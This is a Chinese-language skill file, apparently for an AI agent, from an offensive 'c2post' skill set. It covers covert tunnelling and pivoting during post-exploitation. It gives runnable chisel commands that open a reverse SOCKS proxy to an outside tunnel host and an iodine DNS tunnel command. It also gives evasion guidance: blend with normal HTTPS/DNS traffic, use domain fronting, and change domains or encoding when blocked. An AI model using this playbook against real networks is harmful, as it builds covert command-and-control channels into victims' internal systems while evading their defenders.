---
name: rift-tunnel
description: 隧道与 Pivot：DNS/ICMP/HTTP 隧道、端口转发、多层跳板。「隧道」「tunnel」「pivot」这类输入出现时。
metadata:
  author: wzzbl
  parent: rift-c2post
  tags: [rift, leaf, rift-c2post]
  keys: ["隧道", "tunnel", "pivot", "转发", "DNS", "ICMP", "socks", "frp"]
---

# rift-tunnel · 隧道与 Pivot

DNS/ICMP/HTTP 隧道、端口转发、多层跳板。

**父技能**：`rift-c2post`　｜　**关键词**：隧道、tunnel、pivot、转发、DNS、ICMP、socks、frp

## 作业四步

1. **定位** —— 先算可达性：哪些协议能出、哪些端口能进、有没有代理链。
2. **最小动作** —— 优先选与正常流量同形的通道（HTTPS/DNS），再谈性能。
3. **判定** —— 交转发命令 + 链路图 + 带宽/延迟实测 + 断线重连方式。
4. **换路** —— 主路两三次没有增量就换入口：换工具 / 换参数 / 换编码 / 换面；把排除项写进结论。

## 决策表

| 隧道 | 适用 | 特点 |
| --- | --- | --- |
| DNS | 只允许 DNS 出网 | 慢，适合小数据/心跳 |
| ICMP | 允许 ping | 常被限速 |
| HTTP(S) | 常规出网 | 易被代理检测 |
| WebSocket | 长连接 | 需服务端支持 |
| SOCKS | 多层内网 | 配合代理链 |

## 最小可执行串

```bash
# 常见工具：chisel / frp / iodine / dnscat2（按场景选）
# 服务端
chisel server -p 8080 --reverse
# 客户端
chisel client http://TUNNEL_HOST:8080 R:socks

# DNS 隧道
iodine -f -P PASSWORD TUNNEL_HOST
```

## 判据

- `hit`：通过隧道访问到目标内网服务，且稳定
- 记录：隧道类型、带宽、延迟、可访问网段
- 只建立连接不能访问：`unverified`

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| DNS 隧道被限 | 降频、换域名、换编码 |
| HTTP 被代理拦 | 换 WebSocket/域前置 |
| 带宽不足 | 只传命令与结果，不传文件 |
| 多层不通 | 逐跳验证路由与代理链 |

## 参数

| 占位符 | 含义 |
| --- | --- |
| `HOST` | 主机名或 IP |
| `PORT` | 端口 |
| `TUNNEL` | 隧道类型 |
| `C2_HOST` | C2 主机 |
| `PROXY_POOL` | 代理池 |

## 交付

可执行产物 + 判据：命令/请求可复现，命中与假点各给一条。

当前:对象 / 结果 / 下一步
